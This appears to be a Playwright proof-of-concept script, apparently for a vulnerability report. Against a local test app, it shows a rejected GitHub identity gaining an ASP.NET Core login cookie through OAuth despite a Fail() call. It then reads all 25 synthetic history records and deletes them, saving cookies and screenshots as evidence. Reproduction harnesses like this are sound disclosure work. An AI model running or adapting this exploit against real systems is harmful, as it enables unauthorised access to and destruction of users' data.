import { chromium } from 'playwright';
import fs from 'node:fs';
import path from 'node:path';

const baseUrl = process.env.APP_BASE_URL ?? 'http://127.0.0.1:5259';
const output = process.env.EVIDENCE_DIR ?? path.resolve('evidence');
fs.mkdirSync(output, { recursive: true });

const browser = await chromium.launch({ headless: true, args: ['--no-sandbox'] });
const context = await browser.newContext({
  viewport: { width: 1440, height: 900 },
  deviceScaleFactor: 1,
  ignoreHTTPSErrors: true,
});
const page = await context.newPage();

async function evidence(name, content) {
  fs.writeFileSync(path.join(output, name), content);
}

try {
  // START: the ordinary OAuth authorization surface reached from the protected product route.
  await page.goto(`${baseUrl}/history`, { waitUntil: 'domcontentloaded' });
  await page.waitForURL(url => url.hostname === '127.0.0.1' && url.port === '7001');
  await page.getByRole('heading', { name: 'Authorize CompanionApp' }).waitFor();
  await page.getByText('outsider-researcher').waitFor();
  await page.screenshot({ path: path.join(output, '01-start.png'), fullPage: true });

  // EXPLOIT: normal OAuth approval; ASP.NET Core is expected to sign in even after the app calls Fail().
  await page.getByRole('button', { name: 'Authorize application' }).click();
  await page.waitForURL('**/history', { timeout: 30_000 });
  await page.getByRole('heading', { name: 'History' }).waitFor();
  await page.getByText('25 requests').waitFor();

  const cookies = await context.cookies();
  await evidence('authenticated-cookies.json', JSON.stringify(cookies, null, 2));
  const authCookie = cookies.find(cookie =>
    cookie.name === '.AspNetCore.CompanionAppCookie' ||
    cookie.name.includes('CompanionAppCookie') ||
    (cookie.domain === '127.0.0.1' &&
      cookie.path === '/' &&
      !cookie.name.startsWith('.AspNetCore.Correlation.') &&
      !cookie.name.startsWith('.AspNetCore.OpenIdConnect.'))
  );
  if (!authCookie) {
    throw new Error(`Rejected GitHub identity reached protected History but no application cookie was identifiable: ${cookies.map(c => c.name).join(', ')}`);
  }

  const rows = page.locator('tr.request-detail-row');
  if (await rows.count() !== 25) {
    throw new Error(`Expected 25 product history records, found ${await rows.count()}.`);
  }

  await rows.first().click();
  const details = page.locator('.request-details-panel:visible');
  await details.waitFor();
  const detailsText = await details.innerText();
  if (!detailsText.includes('SYNTHETIC_ORG_EXPORT_')) {
    throw new Error('Full saved response content was not exposed in the product history details panel.');
  }
  await page.screenshot({ path: path.join(output, '02-exploit.png'), fullPage: true });
  await evidence('exposed-history-details.txt', detailsText);

  // RESULT: use the product's actual history controls to delete the complete saved request set.
  await page.goto(`${baseUrl}/investigator`, { waitUntil: 'networkidle' });
  await page.getByText('Request history').waitFor();

  let deleted = 0;
  while (true) {
    const deleteButtons = page.locator('button[aria-label^="Delete history item"]');
    const count = await deleteButtons.count();
    if (count === 0) break;

    const first = deleteButtons.first();
    await first.click();
    await page.locator('button.history-delete.confirm').first().click();
    deleted += 1;
    await page.waitForTimeout(100);

    if (deleted > 30) throw new Error('Delete loop exceeded safety bound.');
  }
  if (deleted !== 25) throw new Error(`Expected to delete 25 history records, deleted ${deleted}.`);

  await page.goto(`${baseUrl}/history`, { waitUntil: 'networkidle' });
  await page.getByText('No requests have been saved yet.').waitFor();
  await page.screenshot({ path: path.join(output, '03-result.png'), fullPage: true });

  await evidence('result.txt', [
    'REJECTED_IDENTITY=outsider-researcher',
    'APPLICATION_ALLOWLIST=approved-operator',
    `AUTH_COOKIE_NAME=${authCookie.name}`,
    'AUTH_COOKIE_ISSUED=true',
    'HISTORY_RECORDS_EXPOSED=25',
    `HISTORY_RECORDS_DELETED=${deleted}`,
    `FINAL_URL=${page.url()}`,
  ].join('\n') + '\n');
  await evidence('final-page.html', await page.content());
} finally {
  await browser.close();
}
